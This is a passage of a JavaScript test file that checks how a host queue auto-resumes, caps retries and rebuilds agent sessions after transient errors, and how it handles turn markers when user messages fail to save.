    assert.equal(pending?.maxAttempts, ACP_TRANSIENT_INVALID_ARGUMENT_MAX_CONSECUTIVE_ATTEMPTS);

    for (let i = 0; i < 100; i += 1) {
      const current = progressed.h.maker.sessions.get('r');
      if (current && current !== firstSession && current.sent.length >= 1) break;
      t.mock.timers.tick(500);
      await settle();
    }
    const rebuiltSession = progressed.h.maker.sessions.get('r');
    assert.ok(rebuiltSession && rebuiltSession !== firstSession, 'stale runtime must be closed and rebuilt on retry');
    assert.equal(getSessionProvider('r'), AGY_PROVIDER, 'closeRuntime rebuild must keep session provider');
    rebuiltSession.emit({ type: 'text', data: { text: 'finished after rebuild', isFinal: true } });
    rebuiltSession.emit({ type: 'done', data: {} });
    await settle();
    assert.equal(progressed.response.writableEnded, true);
    assert.deepEqual(progressed.errorRows(), []);
  } finally {
    t.mock.timers.reset();
    await progressed.h.queue.dispose();
  }

  const resumed = await resumeHarness(t, agyOverrides);
  try {
    resumed.session.resumedFromNativeSession = true;
    resumed.session.emit({ type: 'error', data: AGY_400 });
    await settle();
    assert.equal(resumed.response.writableEnded, false, 'resumed native session 400 must auto-resume');
    const pending = resumed.streamed().find(e => e.type === 'error')?.autoResumePending;
    assert.equal(pending?.reason, ACP_TRANSIENT_INVALID_ARGUMENT_AUTO_RESUME_REASON);
    assert.equal(pending?.attempt, 1);
    assert.equal(pending?.maxAttempts, ACP_TRANSIENT_INVALID_ARGUMENT_MAX_CONSECUTIVE_ATTEMPTS);
  } finally {
    t.mock.timers.reset();
    await resumed.h.queue.dispose();
  }
});

test('auto-resume Antigravity stale model catalog with model-group routing: Host recovers fresh first beat, caps consecutive rebuilds at 2, and rebuilds on manual retry', async t => {
  const AGY_PROVIDER = 'acp-plugin:_root__cindy-antigravity-acp:agy';
  const AGY_STALE_CATALOG = {
    reason: 'acp-request-failed',
    message: 'ACP session/prompt failed (-32603): failed to construct executor: unknown model key MODEL_PLACEHOLDER_M532: model not found',
    isTerminal: true,
  };
  const agyOverrides = {
    readModelGroupAutoSwitchMode: async () => 'enabled',
    readSession: async sessionId => ({
      id: sessionId,
      status: 'active',
      agentKind: 'acp',
      model: 'gemini-4-neon',
      workingDir: os.tmpdir(),
      providerId: AGY_PROVIDER,
      permissionMode: 'ask',
      planModeEnabled: false,
    }),
  };
  const assertContinuationOnly = session => {
    const resumedInput = String(session.sent.at(-1));
    assert.notEqual(resumedInput, 'long job', 'the original message must not be sent again');
    assert.match(resumedInput, /continue from where it left off/);
  };
  const waitForRebuild = async (r, previous) => {
    for (let i = 0; i < 100; i += 1) {
      const current = r.h.maker.sessions.get('r');
      if (current && current !== previous && current.sent.length >= 1) return current;
      t.mock.timers.tick(500);
      await settle();
    }
    return r.h.maker.sessions.get('r');
  };

  const emitStaleCatalog = session => {
    const token = session.sendOptions.at(-1)?.turnAttemptToken;
    session.emit({
      type: 'error',
      data: AGY_STALE_CATALOG,
      ...(typeof token === 'number' ? { turnAttemptToken: token } : {}),
    });
  };

  const fresh = await resumeHarness(t, { ...agyOverrides, hasAssistantProgressAfter: async () => false });
  try {
    const firstSession = fresh.session;
    emitStaleCatalog(firstSession);
    await settle();
    assert.equal(fresh.response.writableEnded, false, 'fresh first-beat stale catalog must auto-rebuild');
    const pending = fresh.streamed().find(e => e.type === 'error')?.autoResumePending;
    assert.equal(pending?.reason, ACP_TRANSIENT_MODEL_CATALOG_AUTO_RESUME_REASON);
    assert.equal(pending?.attempt, 1);
    assert.equal(pending?.maxAttempts, ACP_TRANSIENT_MODEL_CATALOG_MAX_CONSECUTIVE_ATTEMPTS);
    const secondSession = await waitForRebuild(fresh, firstSession);
    assert.ok(secondSession && secondSession !== firstSession, 'fresh first-beat stale agy process must be closed and rebuilt');
    assert.equal(String(secondSession.sent.at(-1)), 'long job', 'fresh first-beat rebuild without prior progress must replay the original prompt');
    secondSession.resumedFromNativeSession = true;
    emitStaleCatalog(secondSession);
    await settle();
    const thirdSession = await waitForRebuild(fresh, secondSession);
    assert.ok(thirdSession && thirdSession !== secondSession, 'second fresh first-beat stale catalog must rebuild once more');
    assert.equal(String(thirdSession.sent.at(-1)), 'long job', 'second fresh first-beat rebuild with zero progress must still replay the original prompt');
    thirdSession.emit({ type: 'text', data: { text: 'first-beat recovered', isFinal: true } });
    thirdSession.emit({ type: 'done', data: {} });
    await settle();
    assert.equal(fresh.response.writableEnded, true);
    assert.deepEqual(fresh.errorRows(), []);
  } finally {
    t.mock.timers.reset();
    await fresh.h.queue.dispose();
  }

  const recovered = await resumeHarness(t, agyOverrides);
  try {
    const firstSession = recovered.session;
    firstSession.emit({ type: 'text', data: { text: 'inspected files', isFinal: true } });
    firstSession.emit({ type: 'error', data: AGY_STALE_CATALOG });
    await settle();
    assert.equal(recovered.response.writableEnded, false, 'stale catalog after progress must auto-resume');
    const pending = recovered.streamed().find(e => e.type === 'error')?.autoResumePending;
    assert.equal(pending?.reason, ACP_TRANSIENT_MODEL_CATALOG_AUTO_RESUME_REASON);
    assert.equal(pending?.attempt, 1);
    assert.equal(pending?.maxAttempts, ACP_TRANSIENT_MODEL_CATALOG_MAX_CONSECUTIVE_ATTEMPTS);
    const rebuiltSession = await waitForRebuild(recovered, firstSession);
    assert.ok(rebuiltSession && rebuiltSession !== firstSession, 'stale agy process must be closed and rebuilt before continuing');
    assert.equal(getSessionProvider('r'), AGY_PROVIDER, 'closeRuntime rebuild must keep session provider');
    assertContinuationOnly(rebuiltSession);
    rebuiltSession.emit({ type: 'text', data: { text: 'finished after rebuild', isFinal: true } });
    rebuiltSession.emit({ type: 'done', data: {} });
    await settle();
    assert.equal(recovered.response.writableEnded, true);
    assert.deepEqual(recovered.errorRows(), []);
  } finally {
    t.mock.timers.reset();
    await recovered.h.queue.dispose();
  }

  const resumed = await resumeHarness(t, agyOverrides);
  try {
    const firstSession = resumed.session;
    firstSession.resumedFromNativeSession = true;
    firstSession.emit({ type: 'error', data: AGY_STALE_CATALOG });
    await settle();
    assert.equal(resumed.response.writableEnded, false, 'resumed native session must auto-resume without prior output');
    const pending = resumed.streamed().find(e => e.type === 'error')?.autoResumePending;
    assert.equal(pending?.reason, ACP_TRANSIENT_MODEL_CATALOG_AUTO_RESUME_REASON);
    assert.equal(pending?.attempt, 1);
    const rebuiltSession = await waitForRebuild(resumed, firstSession);
    assert.ok(rebuiltSession && rebuiltSession !== firstSession, 'stale agy process must be rebuilt for a resumed native session');
    assertContinuationOnly(rebuiltSession);
  } finally {
    t.mock.timers.reset();
    await resumed.h.queue.dispose();
  }

  const repeated = await resumeHarness(t, agyOverrides);
  try {
    const firstSession = repeated.session;
    firstSession.emit({ type: 'text', data: { text: 'inspected files', isFinal: true } });
    emitStaleCatalog(firstSession);
    await settle();
    const secondSession = await waitForRebuild(repeated, firstSession);
    assert.ok(secondSession && secondSession !== firstSession);
    secondSession.resumedFromNativeSession = true;
    emitStaleCatalog(secondSession);
    await settle();
    const thirdSession = await waitForRebuild(repeated, secondSession);
    assert.ok(thirdSession && thirdSession !== secondSession, 'second consecutive stale catalog must rebuild once more');
    thirdSession.resumedFromNativeSession = true;
    emitStaleCatalog(thirdSession);
    await settle();
    for (let i = 0; i < 30; i += 1) {
      t.mock.timers.tick(500);
      await settle();
    }
    assert.equal(repeated.h.maker.sessions.get('r'), thirdSession, 'a third stale catalog in a row must not auto-rebuild again');
    assert.equal(repeated.response.writableEnded, true);
    const last = repeated.streamed().filter(e => e.type === 'error').at(-1);
    assert.equal(last.autoResumePending, undefined);
    assert.equal(repeated.errorRows().length, 1);

    await repeated.h.queue.retryLastError('r');
    const manualRebuiltSession = await waitForRebuild(repeated, thirdSession);
    assert.ok(manualRebuiltSession && manualRebuiltSession !== thirdSession, 'manual retryLastError must close and rebuild the poisoned agy process');
    manualRebuiltSession.emit({ type: 'text', data: { text: 'recovered on manual retry', isFinal: true } });
    manualRebuiltSession.emit({ type: 'done', data: {} });
    await settle();
    assert.equal(repeated.h.queue.projection('r').error, null);
  } finally {
    t.mock.timers.reset();
    await repeated.h.queue.dispose();
  }
});

test('auto-resume Antigravity executor missing-tool-step failure: Host rebuilds after progress, caps consecutive rebuilds at 2, and rebuilds poisoned runtime on manual retry', async t => {
  const AGY_PROVIDER = 'acp-plugin:_root__cindy-antigravity-acp:agy';
  const AGY_EXECUTOR_STEP_ERROR = {
    reason: 'acp-request-failed',
    message: 'ACP session/prompt failed (-32603): agent executor error: expected tool step at index 250, got CORTEX_STEP_TYPE_UNSPECIFIED',
    isTerminal: true,
  };
  const agyOverrides = {
    readSession: async sessionId => ({
      id: sessionId,
      status: 'active',
      agentKind: 'acp',
      model: 'gemini-4-neon',
      workingDir: os.tmpdir(),
      providerId: AGY_PROVIDER,
      permissionMode: 'ask',
      planModeEnabled: false,
    }),
  };
  const assertContinuationOnly = session => {
    const resumedInput = String(session.sent.at(-1));
    assert.notEqual(resumedInput, 'long job', 'the original message must not be sent again');
    assert.match(resumedInput, /continue from where it left off/);
  };
  const waitForRebuild = async (r, previous) => {
    for (let i = 0; i < 100; i += 1) {
      const current = r.h.maker.sessions.get('r');
      if (current && current !== previous && current.sent.length >= 1) return current;
      t.mock.timers.tick(500);
      await settle();
    }
    return r.h.maker.sessions.get('r');
  };
  const emitExecutorStepError = session => {
    const token = session.sendOptions.at(-1)?.turnAttemptToken;
    session.emit({
      type: 'error',
      data: AGY_EXECUTOR_STEP_ERROR,
      ...(typeof token === 'number' ? { turnAttemptToken: token } : {}),
    });
  };

  const fresh = await resumeHarness(t, agyOverrides);
  try {
    const firstSession = fresh.session;
    emitExecutorStepError(firstSession);
    await settle();
    assert.equal(fresh.response.writableEnded, true, 'fresh turn without observed progress must not auto-continue');
    assert.equal(fresh.errorRows().length, 1);
  } finally {
    t.mock.timers.reset();
    await fresh.h.queue.dispose();
  }

  const repeated = await resumeHarness(t, agyOverrides);
  try {
    const firstSession = repeated.session;
    firstSession.emit({ type: 'tool_use', data: { id: 'tool-1', name: 'run_command', input: { command: 'ls' } } });
    emitExecutorStepError(firstSession);
    await settle();
    assert.equal(repeated.response.writableEnded, false, 'executor step error after tool_use must auto-rebuild and continue');
    const pending = repeated.streamed().find(e => e.type === 'error')?.autoResumePending;
    assert.equal(pending?.reason, ACP_TRANSIENT_EXECUTOR_STEP_AUTO_RESUME_REASON);
    assert.equal(pending?.attempt, 1);
    assert.equal(pending?.maxAttempts, ACP_TRANSIENT_EXECUTOR_STEP_MAX_CONSECUTIVE_ATTEMPTS);

    const secondSession = await waitForRebuild(repeated, firstSession);
    assert.ok(secondSession && secondSession !== firstSession, 'poisoned agy runtime must be closed and rebuilt');
    assert.equal(getSessionProvider('r'), AGY_PROVIDER, 'closeRuntime rebuild must keep session provider');
    assertContinuationOnly(secondSession);

    secondSession.resumedFromNativeSession = true;
    emitExecutorStepError(secondSession);
    await settle();
    const thirdSession = await waitForRebuild(repeated, secondSession);
    assert.ok(thirdSession && thirdSession !== secondSession, 'second consecutive executor step error must rebuild once more');
    assertContinuationOnly(thirdSession);

    thirdSession.resumedFromNativeSession = true;
    emitExecutorStepError(thirdSession);
    await settle();
    for (let i = 0; i < 30; i += 1) {
      t.mock.timers.tick(500);
      await settle();
    }
    assert.equal(repeated.h.maker.sessions.get('r'), thirdSession, 'a third executor step error in a row must stop auto-rebuilding');
    assert.equal(repeated.response.writableEnded, true);
    const last = repeated.streamed().filter(e => e.type === 'error').at(-1);
    assert.equal(last.autoResumePending, undefined);
    assert.equal(repeated.errorRows().length, 1);

    await repeated.h.queue.retryLastError('r');
    const manualRebuiltSession = await waitForRebuild(repeated, thirdSession);
    assert.ok(manualRebuiltSession && manualRebuiltSession !== thirdSession, 'manual retryLastError must close and rebuild the poisoned agy process');
    manualRebuiltSession.emit({ type: 'text', data: { text: 'recovered on manual retry', isFinal: true } });
    manualRebuiltSession.emit({ type: 'done', data: {} });
    await settle();
    assert.equal(repeated.h.queue.projection('r').error, null);
  } finally {
    t.mock.timers.reset();
    await repeated.h.queue.dispose();
  }
});

test('host auto-resume recovers verified upstream-server-error turns and caps consecutive retries', async t => {
  const upstreamError = {
    type: 'error',
    data: {
      reason: UPSTREAM_SERVER_ERROR_REASON,
      message: 'The upstream model service returned a server error.',
      isTerminal: true,
    },
  };
  const r = await resumeHarness(t);
  try {
    r.session.emit(upstreamError);
    await settle();
    assert.equal(r.response.writableEnded, false);
    const pending = r.streamed().find(e => e.type === 'error')?.autoResumePending;
    assert.equal(pending?.reason, UPSTREAM_SERVER_ERROR_REASON);
    assert.equal(pending?.attempt, 1);
    assert.equal(pending?.maxAttempts, UPSTREAM_SERVER_ERROR_MAX_CONSECUTIVE_ATTEMPTS);

    await r.backoff(2);
    assert.equal(r.session.sent.length, 2);
    r.session.emit({ type: 'text', data: { text: 'recovered after upstream server error', isFinal: true } });
    r.session.emit({ type: 'done', data: {} });
    await settle();
    assert.equal(r.response.writableEnded, true);
    assert.deepEqual(r.errorRows(), []);
  } finally {
    t.mock.timers.reset();
    await r.h.queue.dispose();
  }

  const exhausted = await resumeHarness(t);
  try {
    const emitUpstreamError = () => {
      const token = exhausted.session.sendOptions.at(-1)?.turnAttemptToken;
      exhausted.session.emit({
        ...upstreamError,
        ...(typeof token === 'number' ? { turnAttemptToken: token } : {}),
      });
    };
    for (let attempt = 1; attempt <= UPSTREAM_SERVER_ERROR_MAX_CONSECUTIVE_ATTEMPTS; attempt += 1) {
      emitUpstreamError();
      await settle();
      assert.equal(exhausted.response.writableEnded, false);
      await exhausted.backoff(attempt + 1);
    }
    emitUpstreamError();
    await settle();
    assert.equal(exhausted.response.writableEnded, true);
    assert.equal(exhausted.errorRows().length, 1);
    assert.equal(exhausted.session.sent.length, UPSTREAM_SERVER_ERROR_MAX_CONSECUTIVE_ATTEMPTS + 1);
  } finally {
    t.mock.timers.reset();
    await exhausted.h.queue.dispose();
  }
});

test('auto-resume budget: a person\'s message after a spent budget is resumed again', async t => {
  const r = await resumeHarness(t);
  let sent = 2;
  for (; sent < INTERRUPTED_TURN_MAX_EPISODE_ATTEMPTS * 2 + 2; sent += 1) {
    await r.interrupt();
    if (r.response.writableEnded) break;
    await r.backoff(sent);
  }
  assert.equal(r.response.writableEnded, true, 'the budget is spent');
  const before = r.session.sent.length;
  await r.h.queue.enqueue('r', { clientId: 'b', text: 'try once more' });
  await r.dispatched(before + 1);
  assert.equal(r.session.sent.length, before + 1);
  await r.interrupt();
  await r.backoff(before + 2);
  assert.equal(r.session.sent.length, before + 2, 'the new message\'s turn is resumed');
  t.mock.timers.reset();
  await r.h.queue.dispose();
});

test('a failed user row leaves its input to retry or replace, and is never written later', async t => {
  let failUser = true;
  const attempts = [];
  const hub = createEventHub();
  const h = createHarness({ hub, persistMessage: async (sessionId, input) => {
    if (input.role === 'user') { attempts.push(input.clientId); if (failUser) throw new Error('disk full'); }
    h.persisted.push({ sessionId, ...input });
  } });
  t.after(() => h.queue.dispose());
  const writes = [];
  const response = Object.assign(new EventEmitter(), { writableEnded: false, headersSent: false,
    writeHead() { this.headersSent = true; }, write(chunk) { writes.push(String(chunk)); },
    end(chunk) { if (chunk) writes.push(String(chunk)); this.writableEnded = true; this.emit('close'); } });
  const chat = createChatHandler({ events: hub, readSession: async id => ({ id, status: 'active' }),
    enqueue: (id, input) => h.queue.enqueue(id, input), inputStatus: (id, clientId) => h.queue.inputStatus(id, clientId) });
  await chat(Readable.from([Buffer.from(JSON.stringify({ sessionId: 'u', clientId: 'a', prompt: 'first' }))]), response);
  await waitFor(() => h.queue.projection('u').error === 'disk full');
  const session = () => h.maker.sessions.get('u');
  const userRows = () => h.persisted.filter(row => row.role === 'user').map(row => row.clientId);
  assert.deepEqual(session()?.sent ?? [], []);
  assert.equal(h.queue.projection('u').queuePaused, false, 'reply writes are not paused');
  assert.equal(h.queue.projection('u').errorRetryText, 'first');
  assert.equal(response.writableEnded, true);
  const streamed = writes.filter(w => w.startsWith('data:')).map(w => JSON.parse(w.slice(5)));
  assert.ok(streamed.some(e => e.type === 'input_receipt' && e.status === 'interrupted'));
  assert.equal(await h.queue.inputStatus('u', 'a'), 'interrupted');
  failUser = false;
  await h.queue.enqueue('u', { clientId: 'b', text: 'instead' });
  await waitFor(() => session()?.sent.length === 1);
  session().emit({ type: 'text', data: { text: 'answer', isFinal: true } });
  session().emit({ type: 'done', data: {} });
  await waitFor(() => !h.queue.projection('u').turnInProgress);
  await h.queue.resume('u');
  await settle();
  assert.deepEqual(session().sent, ['instead']);
  assert.deepEqual(userRows(), ['b']);
  assert.deepEqual(attempts, ['a', 'b']);
});

test('an auto-resume whose user row fails leaves the task able to resume again', async t => {
  let failResumeRow = true;
  let resumeRowAttempts = 0;
  const r = await resumeHarness(t, { persistMessage: async (sessionId, input) => {
    if (input.role === 'user' && input.agentMeta?.autoResume === true) {
      resumeRowAttempts += 1;
      if (failResumeRow) throw new Error('disk full');
    }
  } });
  await r.interrupt();
  for (let i = 0; i < 100 && resumeRowAttempts === 0; i += 1) { t.mock.timers.tick(500); await settle(); }
  await settleUntil(() => resumeRowAttempts > 0, 'the resume reached its user row');
  assert.equal(resumeRowAttempts, 1, 'the resume reached its user row');
  assert.equal(r.session.sent.length, 1, 'the resume whose row failed was not sent');
  failResumeRow = false;
  await r.h.queue.enqueue('r', { clientId: 'b', text: 'carry on' });
  await r.dispatched(2);
  assert.equal(r.session.sent.length, 2);
  await r.interrupt();
  await r.backoff(3);
  assert.equal(r.session.sent.length, 3, 'the next interrupted turn is resumed');
  t.mock.timers.reset();
  await r.h.queue.dispose();
});

test('a retried user row is written and sent once', async t => {
  let failUser = true;
  const h = createHarness({ persistMessage: async (sessionId, input) => {
    if (input.role === 'user' && failUser) throw new Error('disk full');
    h.persisted.push({ sessionId, ...input });
  } });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue('v', { clientId: 'a', text: 'first' });
  await waitFor(() => h.queue.projection('v').error === 'disk full');
  failUser = false;
  await h.queue.retryLastError('v');
  await waitFor(() => h.maker.sessions.get('v')?.sent.length === 1);
  await settle();
  assert.deepEqual(h.maker.sessions.get('v').sent, ['first']);
  assert.deepEqual(h.persisted.filter(row => row.role === 'user').map(row => row.clientId), ['a']);
});

test('auto-resume exit 3: a new message during the wait cancels the resume and ends the stream interrupted', async t => {
  const r = await resumeHarness(t);
  await r.interrupt();
  await r.h.queue.enqueue('r', { clientId: 'b', text: 'never mind, do this instead' });
  await r.dispatched(2);
  await settle();
  assert.equal(r.response.writableEnded, true);
  assert.ok(r.streamed().some(e => e.type === 'input_receipt' && e.status === 'interrupted'));
  assert.equal(r.errorRows().length, 1);
  t.mock.timers.tick(30_000); await settle();
  assert.deepEqual(r.session.sent, ['long job', 'never mind, do this instead']);
  assert.notEqual(await r.h.queue.inputStatus('r', 'a'), 'running');
  t.mock.timers.reset();
  await r.h.queue.dispose();
});

test('auto-resume exit 4: a stop during the wait ends the stream interrupted, with the error row once', async t => {
  const r = await resumeHarness(t);
  await r.interrupt();
  await r.h.queue.stop('r');
  await settle();
  assert.equal(r.response.writableEnded, true);
  assert.equal(r.errorRows().length, 1);
  t.mock.timers.tick(30_000); await settle();
  assert.equal(r.session.sent.length, 1, 'no resume after the stop');
  t.mock.timers.reset();
  await r.h.queue.dispose();
  assert.equal(r.errorRows().length, 1);
});

test('auto-resume exit 5: closing the task during the wait ends the stream interrupted, with the error row once', async t => {
  const r = await resumeHarness(t);
  await r.interrupt();
  await r.h.queue.disposeSession('r');
  await settle();
  assert.equal(r.response.writableEnded, true);
  assert.equal(r.errorRows().length, 1);
  t.mock.timers.tick(30_000); await settle();
  assert.equal(r.session.sent.length, 1);
  t.mock.timers.reset();
  await r.h.queue.dispose();
});

test('auto-resume exit 6: a Host shutdown during the wait gives the resume up first and writes the error row once', async t => {
  const r = await resumeHarness(t);
  await r.interrupt();
  await r.h.queue.dispose();
  assert.equal(r.errorRows().length, 1);
  t.mock.timers.tick(30_000); await settle();
  assert.equal(r.session.sent.length, 1);
  t.mock.timers.reset();
});

const MARKER_COLUMNS = 'SELECT active_turn_started_at AS activeTurnStartedAt, last_turn_ended_at AS lastTurnEndedAt FROM sessions WHERE id = ?';
const isMarkerOpen = marker => typeof marker.activeTurnStartedAt === 'number' && marker.activeTurnStartedAt > (marker.lastTurnEndedAt ?? 0);

async function undispatchedMarkerTask(id, { previousStart = null, markEnded } = {}) {
  await unitDatabase.exec('DELETE FROM sessions WHERE id = ?', [id]);
  await unitDatabase.exec(`INSERT INTO sessions(id,source,status,created_at,updated_at,active_turn_started_at)
    VALUES (?,'desktop','active',1,1,?)`, [id, previousStart]);
  const marker = async () => { await drainSessionActiveTurnWrites(id); return unitDatabase.queryOne(MARKER_COLUMNS, [id]); };
  const state = { markerWritten: 0 };
  return {
    marker,
    restartContinuations: async () => countStartupMarkerContinuations(id, await marker(), '/tmp', () => false),
    state,
    deps: {
      readSession: async sessionId => ({ id: sessionId, status: 'active', agentKind: 'claude-code', model: 'stored-model',
        workingDir: '/tmp', providerId: 'xd', permissionMode: 'ask', planModeEnabled: false,
        ...(await unitDatabase.queryOne(MARKER_COLUMNS, [sessionId])) }),
      markStarted: async (...args) => { await markSessionTurnStartedDurable(...args); state.markerWritten += 1; },
      markEnded: markEnded ?? ((sessionId, at, _admission, assertUndispatched) => markSessionTurnEndedDurable(sessionId, at, assertUndispatched)),
    },
  };
}

function failSessionSends(h, wrap) {
  const create = h.maker.createSession;
  h.maker.createSession = async options => {
    const session = await create(options);
    const send = session.send;
    session.send = (text, opts = {}) => wrap(send, text, opts);
    return session;
  };
}

test('a user row that fails to save leaves no turn for a restart to resume, and the next message still runs', async t => {
  const id = 'undispatched-user-row';
  const task = await undispatchedMarkerTask(id);
  let failUser = true;
  const h = createHarness({ ...task.deps, persistMessage: async (sessionId, input) => {
    if (input.role === 'user' && failUser) throw new Error('disk full');
    h.persisted.push({ sessionId, ...input });
  } });
  t.after(() => h.queue.dispose());
  await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
  await waitFor(() => h.queue.projection(id).error === 'disk full');
  assert.equal(task.state.markerWritten, 1, 'the send opened the marker before the row failed');
  assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
  assert.equal(await task.restartContinuations(), 0);
  assert.equal(h.maker.sessions.get(id)?.sent.length ?? 0, 0, 'the engine never got the message');
  failUser = false;
  await h.queue.retryLastError(id);
  await waitFor(() => h.maker.sessions.get(id)?.sent.length === 1);
  assert.equal(isMarkerOpen(await task.marker()), true, 'the retried turn opens its own marker');
  h.maker.sessions.get(id).emit({ type: 'done', data: {} });
  await settle();
  assert.equal(isMarkerOpen(await task.marker()), false);
  assert.equal(await task.restartContinuations(), 0);
});

test('an auto-resume whose user row fails to save leaves no turn for a restart to resume', async t => {
  const task = await undispatchedMarkerTask('r');
  const rows = [];
  let failResumeRow = false;
  let resumeRowAttempts = 0;
  const r = await resumeHarness(t, { ...task.deps, persistMessage: async (_sessionId, input) => {
    if (input.role === 'user' && input.agentMeta?.autoResume === true) {
      resumeRowAttempts += 1;
      if (failResumeRow) throw new Error('disk full');
    }
    rows.push({ sessionId: _sessionId, ...input });
  } });
  t.after(async () => { t.mock.timers.reset(); await r.h.queue.dispose(); });
  failResumeRow = true;
  await r.interrupt();
  for (let i = 0; i < 100 && resumeRowAttempts === 0; i += 1) { t.mock.timers.tick(500); await settle(); }
  await settleUntil(() => resumeRowAttempts > 0, 'the resume reached its user row');
  await settle();
  assert.equal(task.state.markerWritten, 2, 'the resume opened the marker again');
  assert.equal(r.session.sent.length, 1, 'the resume was not sent');
  assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
  assert.equal(await task.restartContinuations(), 0);
  assert.equal(r.response.writableEnded, true, 'the stream ends on the interruption');
  assert.deepEqual(rows.filter(row => row.role === 'error').map(row => row.content.message), ['Upstream overloaded'], 'and its error row is written once');
});

test('a resume of an interrupted turn whose own send fails keeps the interrupted turn for exactly one restart resume', async t => {
  const id = 'undispatched-startup-resume';
  const task = await undispatchedMarkerTask(id, { previousStart: Date.now() - 60_000 });
  let failUser = true;
  const h = createHarness({ ...task.deps, persistMessage: async (sessionId, input) => {
    if (input.role === 'user' && failUser) throw new Error('disk full');
    h.persisted.push({ sessionId, ...input });
  } });
  t.after(() => h.queue.dispose());
  assert.equal(await task.restartContinuations(), 1, 'the interrupted turn is waiting for a resume');
  await h.queue.enqueue(id, { clientId: 'continue', text: 'continue' });
  await waitFor(() => h.queue.projection(id).error === 'disk full');
  assert.equal(task.state.markerWritten, 1);
  assert.equal(isMarkerOpen(await task.marker()), true, 'the failed resume does not drop the interrupted turn');
  assert.equal(await task.restartContinuations(), 1, 'a restart resumes it once');
  failUser = false;
  await h.queue.retryLastError(id);
  await waitFor(() => h.maker.sessions.get(id)?.sent.length === 1);
  h.maker.sessions.get(id).emit({ type: 'done', data: {} });
  await settle();
  assert.equal(isMarkerOpen(await task.marker()), false);
  assert.equal(await task.restartContinuations(), 0, 'and once it ran it is not resumed again');
});

for (const resumed of [false, true]) {
  test(`stopping ${resumed ? 'a resume of an interrupted turn' : 'a send'} before it is dispatched reports it interrupted and leaves nothing for a restart to resume`, async t => {
    const id = `undispatched-stopped-${resumed}`;
    const task = await undispatchedMarkerTask(id, { previousStart: resumed ? Date.now() - 60_000 : null });
    const h = createHarness(task.deps);
    t.after(() => h.queue.dispose());
    const reached = Promise.withResolvers();
    const refused = Promise.withResolvers();
    const engineAborted = Promise.withResolvers();
    const create = h.maker.createSession;
    h.maker.createSession = async options => {
      const session = await create(options);
      const { send, abort } = session;
      session.abort = async (...args) => { await engineAborted.promise; return abort.apply(session, args); };
      session.send = (text, opts = {}) => send(text, { ...opts,
        resolveAutoReviewUserIntent: () => new Promise((_resolve, reject) => {
          reached.resolve();
          opts.signal.addEventListener('abort', () => { reject(opts.signal.reason); refused.resolve(); }, { once: true });
        }) });
      return session;
    };
    await h.queue.enqueue(id, { clientId: 'a', text: 'continue' });
    await reached.promise;
    assert.equal(task.state.markerWritten, 1);
    const stopping = h.queue.stop(id);
    await refused.promise;
    await settle();
    engineAborted.resolve();
    await stopping;
    await settle();
    assert.equal(h.maker.sessions.get(id)?.sent.length ?? 0, 0);
    assert.ok(h.events.some(e => e.type === 'input_receipt' && e.sessionId === id && e.status === 'interrupted'),
      JSON.stringify(h.events.filter(e => e.sessionId === id).map(e => [e.type, e.status])));
    assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
    assert.equal(await task.restartContinuations(), 0, 'a stopped task is not resumed on restart');
  });
}

const UNDISPATCHED_FAILURES = {
  'the provider check before vendor dispatch': task => {
    let armed = false;
    return { deps: {
      markStarted: async (...args) => { await task.deps.markStarted(...args); armed = true; },
      assertProviderExecutionSupported: () => { if (armed) { armed = false; throw new Error('provider removed'); } },
    } };
  },
  'a dispatch precondition': () => ({ arrange: h => failSessionSends(h, (send, text, opts) => send(text, { ...opts,
    onDispatching: () => { throw new Error('REMOTE_OPTIMISTIC_INPUT_SUPERSEDED: input preparation was superseded'); } })) }),
  'the continuation check before dispatch': () => ({ arrange: h => failSessionSends(h, (send, text, opts) => send(text, { ...opts,
    resolveAutoReviewUserIntent: async () => { throw new Error('quota continuation refused'); } })) }),
};

for (const [failure, setup] of Object.entries(UNDISPATCHED_FAILURES)) {
  test(`a send refused by ${failure} after the marker was written leaves no turn for a restart to resume`, async t => {
    const id = `undispatched-${failure.replaceAll(' ', '-')}`;
    const task = await undispatchedMarkerTask(id);
    const { deps = {}, arrange } = setup(task);
    const h = createHarness({ ...task.deps, ...deps });
    arrange?.(h);
    t.after(() => h.queue.dispose());
    await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
    await waitFor(() => h.queue.projection(id).error);
    assert.equal(task.state.markerWritten, 1, 'the marker was written before the refusal');
    assert.equal(isMarkerOpen(await task.marker()), false, JSON.stringify(await task.marker()));
    assert.equal(await task.restartContinuations(), 0);
    assert.equal(h.maker.sessions.get(id)?.sent.length ?? 0, 0, 'the engine never got the message');
  });
}

test('a send refused after its task was deleted writes nothing to that task', async t => {
  const id = 'undispatched-after-delete';
  let ends = 0;
  const task = await undispatchedMarkerTask(id, { markEnded: async (sessionId, at, _admission, assertUndispatched) => {
    ends += 1;
    return markSessionTurnEndedDurable(sessionId, at, assertUndispatched);
  } });
  const h = createHarness(task.deps);
  t.after(() => h.queue.dispose());
  const reached = Promise.withResolvers();
  const refuse = Promise.withResolvers();
  failSessionSends(h, (send, text, opts) => send(text, { ...opts,
    resolveAutoReviewUserIntent: async () => { reached.resolve(); await refuse.promise; throw new Error('quota continuation refused'); } }));
  await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
  await reached.promise;
  const deleted = h.queue.disposeSession(id, { deleted: true });
  await settle();
  refuse.resolve();
  await deleted;
  await settle();
  assert.equal(task.state.markerWritten, 1);
  assert.equal(ends, 0, 'the deleted task gets no end write from the old send');
  assert.equal(h.maker.sessions.get(id)?.sent.length ?? 0, 0);
});

const MAYBE_RECEIVED_FAILURES = {
  'reached the engine': { sent: 1, send: async (send, text, opts) => { await send(text, opts); throw new Error('stream lost after the request was written'); } },
  'may have reached the engine': { sent: 0, send: (send, text, opts) => send(text, { ...opts,
    onDispatching: () => { throw new TurnDispatchUnconfirmedError('The remote computer may have received this message.'); } }) },
};

for (const [outcome, failure] of Object.entries(MAYBE_RECEIVED_FAILURES)) {
  test(`a send that failed after it ${outcome} keeps its marker for the restart`, async t => {
    const id = `maybe-received-${failure.sent}`;
    const task = await undispatchedMarkerTask(id);
    const h = createHarness(task.deps);
    t.after(() => h.queue.dispose());
    failSessionSends(h, failure.send);
    await h.queue.enqueue(id, { clientId: 'a', text: 'first' });
    await waitFor(() => h.queue.projection(id).error);
